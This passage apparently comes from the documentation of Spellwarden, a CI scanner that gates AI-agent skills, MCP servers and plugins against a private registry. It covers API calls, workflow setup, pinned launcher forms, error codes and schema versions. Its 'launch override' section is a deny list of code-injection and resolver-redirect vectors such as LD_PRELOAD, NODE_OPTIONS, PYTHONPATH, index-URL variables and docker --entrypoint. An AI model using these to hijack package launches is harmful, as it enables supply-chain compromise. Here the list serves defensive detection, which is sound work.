Only these leave the runner: the token request to your code host, the exchange, the session and policy requests, the registry check and the upload. No whole file is ever sent. Every request is valid UTF-8: a name that is not valid UTF-8 (such as a file name in another encoding), or any text that holds a lone surrogate, is sent and shown in the upload with U+FFFD in its place, since 1.18.0; the reports written on the runner are unchanged. A finding carries an excerpt of at most 300 characters of the matched line, with credentials masked. An MCP server's address leaves only as a hash, and the link that asks for its admission carries the address without user name, query or fragment.

- The exchange sends the organisation slug, the code host's OIDC token (once, to be verified; it is not stored) and the display fields of the run: the scan root, the pull request number, the head commit and the default branch.
- The registry check sends, for each item in scope, its path, line, name and identity: a skill's package hash, a server's address hash, the pinned form of a stdio command, a plugin's or marketplace's repository URL and commit.
- The upload sends the run (repository, scope, kind, event, commits, branch names, run link) and the JSON report, reduced: no `connected.upload`, no probe findings or checklist, at most 50 notices and 50 errors with messages masked and cut to 300 characters, and the caps the organisation's policy states for findings (500, the highest severity first, accepted ones included with their baseline entry), items (2000) and probes (200). If the body is still over its limit, items, then probes, then the lowest findings are dropped. Every cut is recorded in the report's `upload_truncated` and `upload_truncated_fields`.

#### The calls

At most six requests and their retries, all to `https://dash.spellwarden.ai/api` (or your proxy, see "Proxies"). The Spellwarden API accepts HTTPS only, resolves the host and uses public addresses only, and follows no redirect.

| Call | When |
|---|---|
| `GET $ACTIONS_ID_TOKEN_REQUEST_URL&audience=...` | the OIDC token, on GitHub, to your code host's own token endpoint |
| `POST /public/ci/token` | the exchange of that token for a CI token that lasts 15 minutes |
| `GET /orgs` | with a CI key: the organisation the key belongs to, which must hold the CI access |
| `GET /orgs/{slug}/ci/policy` | the CI policy: rules or pack, the gate's posture, the registry name, the limits |
| `POST /orgs/{slug}/ci/registry-check` | the items in scope, only when there is one the gate can identify |
| `POST /orgs/{slug}/ci/scans` | the results, after the exit code is decided and before any output file is written |

Each request has 10 seconds including its body and may answer at most 2 MiB. A 429 is retried once after `Retry-After` (at most 20 seconds); a connection failure before the request was sent, or a 5xx, is retried once after 2 seconds. The upload is not retried after a timeout, because it may still be running. The calls share a budget of 150 seconds counted as time spent inside requests and their waits; the scan, the probes and the organisation rules do not count. A request that would start more than 840 seconds after the exchange is `connected_unavailable`, because the CI token's fifteen minutes are over.

After the first authenticated answer, every failure exits 2, whatever `connected.required` says: an organisation whose pipelines reached Spellwarden has set connected mode up, and an outage then is an incomplete scan, never a pass. An upload that fails is only a notice and never changes the exit code.

#### Run kinds and which events report

The command classes each run:

| Kind | When | Uploaded |
|---|---|---|
| `request` | a pull or merge request (GitHub `pull_request`, `pull_request_target`, `merge_group`; GitLab `merge_request_event`) | yes |
| `default_branch` | a push, schedule or manual run on the default branch (any run of other CI whose branch is `SPELLWARDEN_DEFAULT_BRANCH`) | yes |
| `branch` | any other run | no (the notice `upload_skipped`, reason `branch`) |

The default branch is `SPELLWARDEN_DEFAULT_BRANCH` when set (the Action fills it from the repository or its `default-branch` input), else the event payload's, else GitLab's `CI_DEFAULT_BRANCH`. The server decides in the end and may answer that a run is not reportable: `event_not_reportable` (a `workflow_run` or `issue_comment` run is treated as a request for its settings and gate, but a two-stage workflow that wants results in the dashboard runs the Action in the first stage), `default_branch_unconfirmed` (the repository's default branch is not confirmed yet in the dashboard) or `branch`. Only a CI token's default-branch run changes what the dashboard shows as the repository's current state; a run with a CI key is a key report. In other CI the upload needs a run id: set `SPELLWARDEN_RUN_ID`, or the upload is skipped with the reason `no_run_id`.

#### Pull requests from forks: the two-job recipe

GitHub gives a pull request from a fork no secrets and no OIDC token. A `pull_request` run from a fork is therefore `connected_no_credential`, and `connected.required` decides (see below); if a key is present anyway it is ignored with the notice `fork_free_mode`. To scan outside contributions with the organisation's policy, use two jobs, so that each request is scanned once, by the job that has a credential. The second job runs on `pull_request_target`, with the base repository's secrets and token: check out the head commit with `persist-credentials: false`, run nothing but the Spellwarden Action, and grant only these permissions. The command treats `pull_request_target` as a request of the base repository, never as a fork run: it connects, gates and uploads, takes `head_sha` and `head_ref` from the event payload, and pins `head_sha` in the request links.

```yaml
on:
  pull_request:
  pull_request_target:
jobs:
  same-repository:
    if: github.event_name == 'pull_request' && github.event.pull_request.head.repo.full_name == github.repository
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write
      pull-requests: write
    steps:
      - uses: actions/checkout@<commit>
        with:
          fetch-depth: 0
      - uses: spellwarden-ai/scan@<commit of v1.2.1>  # v1.2.1
        with:
          org: acme
  outside-contribution:
    if: github.event_name == 'pull_request_target' && github.event.pull_request.head.repo.full_name != github.repository
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write
      pull-requests: write
    steps:
      - uses: actions/checkout@<commit>
        with:
          ref: ${{ github.event.pull_request.head.sha }}
          persist-credentials: false
      - uses: spellwarden-ai/scan@<commit of v1.2.1>  # v1.2.1
        with:
          org: acme
```

Dependabot pull requests run in the `same-repository` job and use the exemption below. On GitLab, a merge request whose pipeline runs in a fork's project carries the fork's identity, which no CI connection names unless it lists the fork, so `connected.required` decides. A pipeline run in the parent project for a merge request from a fork is refused at the exchange (`fork_pipeline_unsupported`), see "Unsupported setups".

#### The gate

The gate runs when the organisation's plan has a private registry and its CI policy has the gate on (the default). With the gate off the notice `registry_gate_off` says so; on a plan without a registry nothing is said. The CI policy sets the posture: `scope` (`changed` or `all`), and whether stdio servers and plugins are judged.

| Kind | Judged | Identity |
|---|---|---|
| Skill | every skill package the scan found | the hash of its files (`package_sha256`), with each accepted directory link folded in as the registry computes it (since 1.30.1) |
| Remote MCP server | every server with an `http` or `sse` transport | the hash of its normalised address, query included |
| Stdio MCP server | every `command` server, when the policy judges stdio | the pinned form of the launch, `cmd:...` |
| Plugin | every entry of the repository's own `marketplace.json` with a remote source, when the policy judges plugins | `git:<repository URL>@<commit>` |
| Marketplace | every `extraKnownMarketplaces` declaration of `.claude/settings.json`, when the policy judges plugins; the `enabledPlugins` entries naming it are listed under it | `git:<repository URL>@<commit>` |

An entry that is neither (a server with neither `command` nor `url`, a plugin with a local path as its source) is not judged. An `enabledPlugins` entry whose marketplace is not declared in the repository is listed with the notice `plugin_marketplace_unknown`: the marketplace lives in the user's own settings, which no repository scan sees.

**Scope.** On a request with `scope: changed`, the gate judges what the request added or changed, computed without needing a merge base: a skill when any path under it, or any file one of its followed links points at, changed; a server, stdio entry, plugin or marketplace when its configuration document changed and the base revision's version of that document holds no entry with the same identity (or, for an entry that cannot be identified, the same entry hash); a stdio entry also when a resolver file of its launcher family changed; a marketplace also when an `enabledPlugins` entry under it is new. A new document puts all its entries in scope. On GitHub `pull_request`, when the checkout is the test merge commit, the diff is against its first parent. In every other case, a workflow that checks out the head commit included, the diff is the two-dot `git diff --name-only <base> HEAD`, so a checkout of the head commit compares against the base tip, and files changed on the base branch since the branch point are in scope too. The gate fails closed, so the wider set is safe. Use `fetch-depth: 0` to make the diff cheaper. When the base cannot be read, every item is in scope with the notice `gate_scope_all`. Default-branch runs, other branch runs and `scope: all` judge everything; items out of scope are counted in `registry.out_of_scope` and never become findings on that run, and the default-branch run reports them.

**The check.** One call sends the items in scope that could be identified. Each item the registry does not admit becomes an `SW-REG-001` finding (skill, plugin, marketplace) or `SW-REG-002` finding (server, stdio) at the item's location, severity high, with a link to request its admission in the Markdown report (the section "Not admitted in the private registry"). Each item in scope that could not be identified becomes an `SW-REG-003` finding without any call. With no identifiable item in scope no call is made. If the check cannot be made or answered, the run exits 2 with `registry_check_failed` and writes no `SW-REG` finding.

**Pinned command forms.** A stdio server is identified when it launches one of `npx`, `bunx`, `pnpm dlx`, `uvx`, `pipx run` or `docker run` with every package at an exact version (`npx -y @acme/mcp-fs@1.2.3`, `uvx mcp-server-git==0.6.2`, `pipx run --spec pkg==1.0.0 pkg`, an image as `name@sha256:<64 hex>`). The identity is `cmd:<launcher> <packages>`, then ` src=<registries>` when the launch names a registry or index, then ` args=<32 hex>` when it has any other argument. Before the package or image, every option must be one the launcher is known to take: its quiet flags, its known on/off flags (`npx --ignore-scripts`, `uvx --no-cache`, `docker run --privileged`; the table below lists every one per launcher), its value options, or its registry and index options. A bare `--` ends the launcher's options: the next token is the package. Quiet flags (`-y`, `--yes`, `-q`, `--quiet`, `--silent` for the package launchers; `--rm`, `-i`, `-t`, `--init`, `--name` for Docker) are dropped; the known on/off flags, the value options and every argument after the package go into the hash, and a registry is reduced to scheme, host and path. Any other option, an unknown option written as `--opt=value`, or a cluster of short flags with a letter the scanner does not know leaves the launch unidentifiable, with the reason `unresolved`. The names of the keys in the entry's `env` go into the hash as well (sorted, so an environment variable changes the identity), and their values never do. Pass index credentials through the launcher's credential store, never on the command line: a credential in the command line would be an argument, and it is never uploaded or put in a link, but it would make the launch differ from run to run.

The options accepted before the package or image are exactly these, per launcher. A `-` followed by several letters is read letter by letter, and every letter must be in the launcher's quiet, on/off, value, artefact or registry rows. The overrides row gives a `launch_override` in the `--opt value` and the `--opt=value` form (`pnpm dlx` also refuses any option starting with `--config.`, shown as `--config.<key>`). A test checks this table against the scanner's own lists.

| Launcher | Kind | Options |
| --- | --- | --- |
| `npx` | Quiet flags (dropped) | `-q`, `--quiet`, `--silent`, `-y`, `--yes` |
| `npx` | On/off flags (hashed) | `-d`, `--dangerously-allow-all-scripts`, `-f`, `--force`, `--foreground-scripts`, `--ignore-scripts`, `--include-workspace-root`, `--json`, `--legacy-peer-deps`, `--no`, `--no-audit`, `--no-fund`, `--no-package-lock`, `--no-progress`, `--no-update-notifier`, `--offline`, `--prefer-offline`, `--prefer-online`, `-s`, `--strict-allow-scripts`, `--strict-peer-deps`, `--workspaces` |
| `npx` | Value options (hashed) | `-C`, `-c`, `--cache`, `--call`, `--loglevel`, `--node-arg`, `--prefix`, `-w`, `--workspace` |
| `npx` | Artefact options | `-p`, `--package` |
| `npx` | Registry and index options | `--default-index`, `--extra-index-url`, `--find-links`, `--index`, `--index-url`, `--registry` |
| `npx` | Overrides (launch override) | `--globalconfig`, `--node-options`, `--script-shell`, `--userconfig` |
| `bunx` | Quiet flags (dropped) | `-q`, `--quiet`, `--silent`, `-y`, `--yes` |
| `bunx` | On/off flags (hashed) | `-b`, `--bun`, `--force`, `--no-cache`, `--no-install`, `--no-summary`, `--verbose` |
| `bunx` | Artefact options | `-p`, `--package` |
| `bunx` | Registry and index options | `--default-index`, `--extra-index-url`, `--find-links`, `--index`, `--index-url`, `--registry` |
| `bunx` | Overrides (launch override) | `--globalconfig`, `--node-options`, `--script-shell`, `--userconfig` |
| `pnpm dlx` | Quiet flags (dropped) | `-q`, `--quiet`, `--silent`, `-y`, `--yes` |
| `pnpm dlx` | On/off flags (hashed) | `-c`, `--ignore-scripts`, `--no-color`, `--offline`, `--prefer-offline`, `--shell-mode`, `--use-stderr` |
| `pnpm dlx` | Artefact options | `-p`, `--package` |
| `pnpm dlx` | Registry and index options | `--default-index`, `--extra-index-url`, `--find-links`, `--index`, `--index-url`, `--registry` |
| `pnpm dlx` | Overrides (launch override) | `--globalconfig`, `--node-options`, `--script-shell`, `--userconfig`, `--config.<key>` |
| `uvx` | Quiet flags (dropped) | `-q`, `--quiet`, `--silent`, `-y`, `--yes` |
| `uvx` | On/off flags (hashed) | `--compile-bytecode`, `--isolated`, `--lfs`, `--managed-python`, `-n`, `--no-binary`, `--no-build`, `--no-build-isolation`, `--no-cache`, `--no-config`, `--no-env-file`, `--no-index`, `--no-managed-python`, `--no-progress`, `--no-python-downloads`, `--no-sources`, `--offline`, `--refresh`, `--reinstall`, `--system-certs`, `-U`, `--upgrade`, `-v`, `--verbose` |
| `uvx` | Value options (hashed) | `--allow-insecure-host`, `-b`, `--build-constraints`, `-C`, `-c`, `--cache-dir`, `--color`, `--config-setting`, `--config-settings-package`, `--constraints`, `--exclude-newer`, `--exclude-newer-package`, `--fork-strategy`, `--index-strategy`, `--keyring-provider`, `--link-mode`, `--no-binary-package`, `--no-build-isolation-package`, `--no-build-package`, `--no-sources-package`, `--overrides`, `-P`, `-p`, `--prerelease`, `--python`, `--python-platform`, `--python-preference`, `--refresh-package`, `--reinstall-package`, `--resolution`, `--torch-backend`, `--upgrade-group`, `--upgrade-package`, `--with-editable`, `--with-requirements` |
| `uvx` | Artefact options | `--from`, `-w`, `--with` |
| `uvx` | Registry and index options | `--default-index`, `--extra-index-url`, `-f`, `--find-links`, `-i`, `--index`, `--index-url`, `--registry` |
| `uvx` | Overrides (launch override) | `--config-file`, `--directory`, `--env-file`, `--project` |
| `pipx run` | Quiet flags (dropped) | `-q`, `--quiet`, `--silent`, `-y`, `--yes` |
| `pipx run` | On/off flags (hashed) | `--fetch-missing-python`, `--no-cache`, `--pypackages`, `--system-site-packages`, `--verbose` |
| `pipx run` | Value options (hashed) | `--path`, `--python` |
| `pipx run` | Artefact options | `--spec` |
| `pipx run` | Registry and index options | `--default-index`, `--extra-index-url`, `--find-links`, `--index`, `--index-url`, `--registry` |
| `pipx run` | Overrides (launch override) | `--pip-args` |
| `docker run` | Quiet flags (dropped) | `-i`, `--init`, `--interactive`, `--name`, `--rm`, `-t`, `--tty` |
| `docker run` | On/off flags (hashed) | `-d`, `--detach`, `--no-healthcheck`, `--oom-kill-disable`, `-P`, `--privileged`, `--publish-all`, `-q`, `--quiet`, `--read-only`, `--sig-proxy`, `--use-api-socket` |
| `docker run` | Value options (hashed) | `-a`, `--add-host`, `--annotation`, `--attach`, `--blkio-weight`, `--blkio-weight-device`, `-c`, `--cap-add`, `--cap-drop`, `--cgroup-parent`, `--cgroupns`, `--cidfile`, `--cpu-period`, `--cpu-quota`, `--cpu-rt-period`, `--cpu-rt-runtime`, `--cpu-shares`, `--cpus`, `--cpuset-cpus`, `--cpuset-mems`, `--detach-keys`, `--device`, `--device-cgroup-rule`, `--device-read-bps`, `--device-read-iops`, `--device-write-bps`, `--device-write-iops`, `--dns`, `--dns-option`, `--dns-search`, `--domainname`, `-e`, `--env`, `--env-file`, `--expose`, `--gpus`, `--group-add`, `-h`, `--health-cmd`, `--health-interval`, `--health-retries`, `--health-start-interval`, `--health-start-period`, `--health-timeout`, `--hostname`, `--ip`, `--ip6`, `--ipc`, `--isolation`, `--kernel-memory`, `-l`, `--label`, `--label-file`, `--link`, `--link-local-ip`, `--log-driver`, `--log-opt`, `-m`, `--mac-address`, `--memory`, `--memory-reservation`, `--memory-swap`, `--memory-swappiness`, `--mount`, `--network`, `--network-alias`, `--oom-score-adj`, `-p`, `--pid`, `--pids-limit`, `--platform`, `--publish`, `--pull`, `--restart`, `--runtime`, `--security-opt`, `--shm-size`, `--stop-signal`, `--stop-timeout`, `--storage-opt`, `--sysctl`, `--tmpfs`, `-u`, `--ulimit`, `--user`, `--userns`, `--uts`, `-v`, `--volume`, `--volume-driver`, `--volumes-from`, `-w`, `--workdir` |
| `docker run` | Overrides (launch override) | `--entrypoint` |

**Guard lines.** Since 1.31.0 a stdio server whose entry starts `spellwarden guard --item ITEM [--lock PATH] -- COMMAND [ARG]...` (the command `spellwarden` itself, any path) has the identity of COMMAND and its arguments, as the configuration rules read COMMAND: wrapping a server in the guard does not change how the registry gate judges it. A guard started through another program (`uvx spellwarden guard`, `python -m spellwarden_cli guard`) is judged as that program.

**Plugins and marketplaces.** A plugin or marketplace is identified when its source is a GitHub repository or a URL that names a full 40-character commit (`sha`, or a `ref` that is one). Admitting a marketplace at a commit admits the catalogue at that commit.

**The baseline.** An `SW-REG` finding may be accepted in `.spellwarden/baseline.yml` for at most 90 days, a third cap next to 365 and 30. On a request, `SW-REG` entries are honoured only from the base revision's baseline, even when `--baseline FILE` points elsewhere (the notice `reg_baseline_from_base`). The fingerprint of an `SW-REG-003` finding binds the acceptance to the entry as it stands: a second unpinned entry in the same file, a changed resolver file or an edited unhashable skill is a new finding.

##### Gate reason: unhashable

A skill's package cannot be hashed the way the registry hashes a forge archive of it: a `node_modules`, `.venv`, `venv` or `__pycache__` directory is under it, the walk skipped such a directory, `include` or `exclude` in the settings drops one of its files, a directory link sits on or points at a path the identity leaves out (`.git`, `__MACOSX`, the lock file, `.DS_Store`, a dependency directory or a nested skill) or a name below it holds a tab, a line feed or a carriage return (up to 1.30.0 every accepted directory link made the skill unhashable), or a file under it has the git attribute `export-ignore` or `export-subst`. The finding names the first offending path. Remove the directory or the attribute, keep every file of the skill in the scan, or accept the finding in the baseline.

##### Gate reason: unresolved

The address or the command holds a `${...}` reference, or the address cannot be read (a port out of range, control characters), so its identity would differ on every machine. Write the value out. The same reason applies when an option before the package or image is not one the launcher is known to take (an unknown flag, an unknown `--opt=value`, a cluster of short flags with a letter the scanner does not know): remove the option, or ask for it to be listed.

##### Gate reason: insecure

The server's address starts with `http://`. This is also `SW-CFG-001`. Use `https://`.

##### Gate reason: unpinned

A package is given as a range, a tag, `latest` or without a version, or a plugin or marketplace is not pinned to a full commit. Pin an exact version (or a full commit, or an image digest).

##### Gate reason: unknown launcher

The command is not one of the recognised launchers (`node server.js`, `python -m x`, a path to a program). The registry can admit only a launch it can pin. Launch the server through a pinned `npx`, `uvx` or `docker run` form.

##### Gate reason: launch override

The launch changes what the launcher runs or where it fetches from: `docker run --entrypoint`; for `npx`, `bunx` and `pnpm dlx`, the options `--userconfig`, `--globalconfig`, `--node-options` and `--script-shell` (in the `--opt value` and the `--opt=value` form) and, for `pnpm dlx`, any `--config.<key>` option; for `uvx`, `--config-file`, `--env-file`, `--directory` and `--project`; for `pipx run`, `--pip-args`; or an `env` entry in the list of names that redirect a launcher (`NODE_OPTIONS`, `NODE_PATH`, `PYTHONPATH`, `PYTHONSTARTUP`, `PYTHONHOME`, `PYTHONUSERBASE`, `LD_PRELOAD`, `LD_LIBRARY_PATH`, `DYLD_INSERT_LIBRARIES`, `DYLD_LIBRARY_PATH`, `UV_INDEX`, `UV_INDEX_URL`, `UV_DEFAULT_INDEX`, `UV_EXTRA_INDEX_URL`, `UV_FIND_LINKS`, `PIP_INDEX_URL`, `PIP_EXTRA_INDEX_URL`, `PIP_FIND_LINKS`, `PIPX_DEFAULT_PYTHON`, `BUN_CONFIG_REGISTRY`, `DOCKER_HOST`, `DOCKER_CONFIG`, `PATH`, `BASH_ENV`, `ENV`, `UV_CONFIG_FILE`, `PIP_CONFIG_FILE`, `DOCKER_CONTEXT`, any `npm_config_*`). Remove it from the launch.

##### Gate reason: resolver override

A file of the repository redirects package resolution for the launcher's family: `.npmrc`, `.yarnrc.yml` or `bunfig.toml` with a registry or scope registry line (`npx`, `bunx`, `pnpm dlx`), `uv.toml`, `pip.conf` or `pyproject.toml` with an index entry (`uvx`, `pipx run`). The pinned version would not say which registry serves it. Remove the redirect, or accept the finding in the baseline; a change to any resolver file is a new finding. A resolver file on a developer's own machine is not seen.

#### connected.required and the Dependabot exemption

Everything that stops the command before the first authenticated answer is one of `connected_no_credential` (a fork or Dependabot request, where GitHub withholds secrets; a job without `id-token: write`; an empty key secret), `fork_free_mode`, `connected_auth`, `connected_subscription`, `connected_ci_key_required`, `connected_rate_limited` or `connected_unavailable` on the token request, the exchange or `GET /orgs`. If the settings in force say `connected.required: true`, the run ends with exit code 2 and the error `connected_required` carrying the underlying code. Otherwise it continues in free mode with the notice `connected_fallback` ("Connected mode was not available (<code>); this run applied the baseline rules only and uploaded nothing."), and the first line of the text output says so.

`required` is the repository's statement and cannot live in the organisation's policy, because a run without a credential cannot read the policy. One exemption: a Dependabot pull request whose diff puts no item the gate would judge in scope runs in free mode with the notice `dependabot_free_mode`, so routine dependency updates do not need the `pull_request_target` job. The check assumes every kind, `scope: changed` and a registry; a base that cannot be read puts everything in scope.

#### Errors and their fixes

Every error exits 2.

| Code | What to do |
|---|---|
| `connected_config` | `SPELLWARDEN_ORG` and `SPELLWARDEN_API_KEY` are both set, the slug is not a slug, `--as-of` was given, or the scan root's path cannot be a scan root (its characters must be letters, digits, `.`, `_` and `-`). Set one credential, fix the slug, drop the flag. |
| `connected_key_invalid` | `SPELLWARDEN_API_KEY` is not a CI key. A CI key starts with `swk_`. Create one under Settings, API keys, with access CI. |
| `connected_no_credential` | This job has no OIDC token. Grant `permissions: id-token: write` on GitHub, add the `id_tokens` entry on GitLab, or use a CI key. |
| `connected_auth` | The organisation did not accept this pipeline's identity: <server message>. Check the CI connection under Settings, CI connections, or the SPELLWARDEN_API_KEY secret. |
| `connected_subscription` | The organisation's subscription is not active. Machine access is paused until billing is restored; people can still sign in. |
| `connected_ci_key_required` | Connected mode needs a CI key. Create one under Settings, API keys, with access CI. |
| `connected_forbidden` | The credential is not allowed to do this call. Check the access of the key or the CI connection. |
| `connected_rate_limited` | A Spellwarden limit, not an outage, stopped this call: <server message>. Wait for the time the message names and run again. |
| `connected_unavailable` | Connected mode is not available: the service could not be reached, answered with an error, or has no such route yet. Run again; the budget and the 840 second limit are described above. |
| `connected_required` | This repository requires connected mode (.spellwarden/config.yml) and the run could not connect: <detail>. Fix what the detail names, or set `required: false`. |
| `policy_not_found` | The pack named in .spellwarden/config.yml is not one this organisation allows for CI: <detail>. Name another pack or remove `pack`. |
| `policy_invalid` | The organisation's rules are not a valid pack, or an organisation rule cannot be compiled. Tell an administrator of the organisation; this is a defect on the service. |
| `org_rules_incomplete` | Organisation rule(s) <ids> did not finish on <path> within 10 seconds. The scan is incomplete. Simplify the rule or split the skill. |
| `registry_check_failed` | The private registry could not be checked (<code>). The scan is incomplete. Run again. |
| `registry_check_too_large` | The run has more items to check than one call may carry. Narrow the scan with `include` and `exclude`, or split the repository into scan roots. |

Rules the server left out for this scanner version are the notice `org_rules_skipped`; the exit code does not change, and the dashboard marks the scan incomplete. A pack made for newer rules than the scanner knows is applied when it validates, with the notice `policy_newer_than_scanner`. Organisation rules for MCP servers run on probed servers only: without `--probe` the notice `mcp_rules_need_probe` says so.

#### Proxies

The Spellwarden API and the token endpoint honour `HTTPS_PROXY` (or `https_proxy`) and `NO_PROXY`, with `CONNECT` and the TLS certificate verified end to end against the target host. The proxy's own address is not checked against the public-address rule, because an enterprise proxy is set by the runner's operator; a `user:password@` in the proxy address becomes `Proxy-Authorization: Basic`. Probes and the usage ping keep their own rules and ignore the proxy.

#### Line endings and archives

A package's identity is a hash over its bytes, as a forge archive of its directory holds them. The hash leaves out `.git/`, `__MACOSX/`, any `.DS_Store`, and three files the command itself reads or writes at the top of the package: `.spellwarden/lock.json`, `.spellwarden/config.yml` and `.spellwarden/baseline.yml`, so a skill at the repository root keeps its identity when the baseline that accepts it is written. Every other path under `.spellwarden/` is hashed. A checkout that rewrites line endings (Windows `core.autocrlf`) is a different package from the one the registry admitted. A forge archive is `git archive` output, which honours `export-ignore` and `export-subst`: a path under a skill with either attribute makes the skill's identity `unhashable`. Inside a work tree the command asks `git check-attr`; outside one, any `.gitattributes` under the scan root that names either attribute makes every skill unhashable. Since 1.30.1 an accepted link to a directory inside a skill is part of its identity: the link, its target and the size and SHA-256 of every file below the target are folded into the hash (`identity.package_hashes`), as the registry folds them for the archive.

#### The test hook

`SPELLWARDEN_API_URL` is for tests. It is honoured only for `http://127.0.0.1:<port>/<path>`, `http://[::1]:<port>/<path>` and `http://localhost:<port>/<path>`; any other value is ignored (`--verbose` says so). When it is honoured the notice `api_url_override` is always printed, and a loopback `ACTIONS_ID_TOKEN_REQUEST_URL` is honoured as well.

#### Unsupported setups

- GitHub Enterprise Server versions without Actions OIDC.
- GitLab versions before 15.7 (no `id_tokens`).
- CI systems other than GitHub and GitLab; they use a CI key.
- An issuer kind whose tokens do not have the recorded shape (the first exchange is refused with `shape_mismatch`).
- A forge whose keys rotate faster than an administrator re-pastes them, when it is not reachable from the internet.
- GitLab pipelines run in the parent project for a merge request from a fork, until such a token has been recorded.

### Schemas and compatibility

`schemas/` holds JSON Schemas (draft 2020-12) for the settings, the baseline, the lock file and the JSON report, including every closed list of values. Readers of the report must ignore fields they do not know; the settings and the baseline refuse them. From 1.0.0, removing or renaming a field or a value, or changing an exit code, is a major version; adding an optional field, a notice code or a rule is a minor one. Since 1.3.0 the report holds an optional `agents` list (one entry per A2A agent card the run read or fetched, written only when there is one), the rule-id pattern of the report and the baseline schema is `^SW-(SKL|MCP|CFG|REG|A2A|ORG)-[0-9]{3}$`, and the settings schema has the `a2a` mapping. A 1.2.x scanner refuses a settings file with an `a2a` mapping (`settings_invalid`, unknown key) and a baseline with an `SW-A2A` entry, as it would any later key or rule; a team that runs two scanner versions against one repository must upgrade both. In the same way a 1.3.x scanner refuses a baseline with an `SW-A2A-019` entry, the rule 1.4.0 added. Unlike `SW-A2A-019`, the rules 1.8.0 added (`SW-SKL-032`, `SW-SKL-036`, `SW-SKL-037`, `SW-CFG-012`, `SW-CFG-013`, rules version `2026.11.1`) keep an older baseline readable: a scanner older than 1.8.0 reads a baseline that names one of them without error, but the entry matches nothing there, so `baseline list` shows it as unmatched, `baseline prune` removes it, and the older scanner reports none of the new findings. `SW-SKL-032` is a malicious-indicator rule, so an entry for it may last at most 30 days from 1.8.0 on. Since 1.2.0 the report holds an optional `connected` block when a run was connected (the credential kind, the organisation, the run, the policy applied, the registry gate's counts and items, and the upload outcome), and `upload_truncated` and `upload_truncated_fields` after an upload that was cut; a free run adds none of them. Since 1.13.0 each finding of the report also holds `tags` (the framework ids of its rule: `owasp_agentic`, `owasp_mcp`, `nist`, `atlas`, `owasp_ast`), an item of kind `instructions` holds `format` and `front_matter`, the lock schema has the item kind `instructions`, and the settings schema has the key `instructions`; the report's `schema` stays 1. Since 1.15.0 the lock schema has the item kind `mcp-tools`, a change in the report's `lock` may name it, and the notice codes `tools_changed` and `tools_not_compared` are new. Since 1.18.0 the report holds an optional `preset` block and each finding an optional `preset_from`, both only when a preset other than `balanced` applied, and the settings schema has the key `preset`; a scanner older than 1.18.0 refuses a settings file with `preset` (`settings_invalid`, unknown key), so a team that runs two scanner versions against one repository upgrades both before setting it. Since 1.21.0 each finding of the report also holds `fix` (its rule's fix sentence) and `rule_url` (its rule's page), both null for an organisation rule, and a finding of SW-CFG-013, SW-A2A-006 or SW-MCP-003 may hold `fix_lines`; the report's `schema` stays 1. Since 1.28.0 a finding may carry `in_tests`, present and `true` only when its file is in tests or fixtures (see [Tests and fixtures](#tests-and-fixtures)); the report's `schema` stays 1. Since 1.31.0 a repository with framework code has new `mcp-server` items, new lock items (a stale lock, exit 3, until `spellwarden lock` runs once) and possibly new `SW-CFG` findings at the source file and line; the error code `framework_code_limit` and the notice code `framework_declaration_computed` are new, and the report's `schema` stays 1. Since 1.31.0 the rule-id pattern of the report and the baseline schema is also `^SW-(SKL|MCP|CFG|REG|A2A|DEP|ORG)-[0-9]{3}$`: a scanner older than 1.31.0 refuses a baseline with an `SW-DEP` entry (`baseline_invalid`), as a 1.2.x scanner refused `SW-A2A`, so a team that runs two scanner versions against one repository upgrades both before accepting an SW-DEP finding. A SW-DEP finding holds `advisory` (the record's id, aliases, address, summary, package, version, fixed version, the source of its severity and whether it came from OSV.dev or the offline database), the report holds `dependencies` when `--osv` or `--osv-db` ran a lookup, the settings schema has the key `osv` (refused by a scanner older than 1.31.0), and the error codes `dependencies_limit` and `osv_db_unusable` and the notice codes `osv_fork_disabled`, `osv_lookup_incomplete`, `osv_record_unread`, `osv_not_looked_up`, `osv_db_age` and `dependency_findings_not_uploaded` are new. Connected mode does not upload SW-DEP findings until the service accepts them. A scan without `--osv` and `--osv-db` writes none of these, and the report's `schema` stays 1. Since 1.31.0 the lock schema's `mcp-tools` item also has format 2, written only by `lock --approve`; a scanner older than 1.31.0 refuses a lock that holds one (exit 2).

Two more promises hold from 1.21.0. A rule id is never reused or renamed: a rule keeps its id for as long as it exists, its title may be reworded, and its id is never given to another rule. A deprecation is announced in this repository's `CHANGELOG.md` at least one minor version before it takes effect. A rule is retired that way: from the release the announcement names, it is no longer in `RuleSet.baseline()`, its id stays reserved and is never given to another rule, and it is listed in [The rules](#the-rules) with the release that retired it. `tests/test_compatibility_pledge.py` holds the scanner to both on every `make check`, and so in the release workflow's build job, against `tests/data/released_rule_ids.json`, the list of every rule id ever released with its title in the release it first shipped in.

## What Spellwarden keeps from your telemetry

Spellwarden's hosted product accepts OpenTelemetry traces and logs over OTLP/HTTP (protobuf or JSON, gzip or not) from agents and gateways at `https://otel.spellwarden.ai` (`/v1/traces` and `/v1/logs`), with an ingest key sent as `Authorization: Bearer` or `x-api-key`. Create the key in the dashboard under Settings, API keys (access Ingest); the page Settings, Runtime traces gives the settings for the OpenTelemetry SDK, Claude Code, the Claude Platform and the OpenTelemetry Collector. The code that decides what it keeps is this package's `spellwarden_scan.otel` (since 1.7.0, standard library only, with its own protobuf reader), and the same code runs on your machine:

```
spellwarden otel normalise PATH --signal traces|logs [--encoding auto|protobuf|json] [--content] [--max-records N] [--max-bytes N]
```

It reads one file (an OTLP/HTTP request body, as your exporter would send it), inflates it when it is gzip, and prints `{"stats", "resources", "records"}` as JSON: every record Spellwarden would keep and the counts of what it would ignore. `--signal` is required for protobuf, since a traces body and a logs body cannot be told apart on the wire; for JSON it is read from `resourceSpans` or `resourceLogs`. `--content` also prints the content Spellwarden keeps only when an owner of your organisation turns content storage on. The command opens no network connection and needs no key; it exits 0, or 2 on a usage error or a body it refuses (the reason is on stderr: `malformed`, `too_large`, `too_many_records`, `too_deep` or `unsupported_encoding`).

The rules, in short:

- **An allow-list.** A field is kept only if the list of fields below names it. Every other attribute, resource attribute, event, link and body is dropped, including `user.id`, `user.email`, `user.account_uuid`, `enduser.id`, `organization.id`, `client.address` and host names. Session ids are kept as sent (cut to 128 characters), except that one shaped like an email address is replaced by a hash.
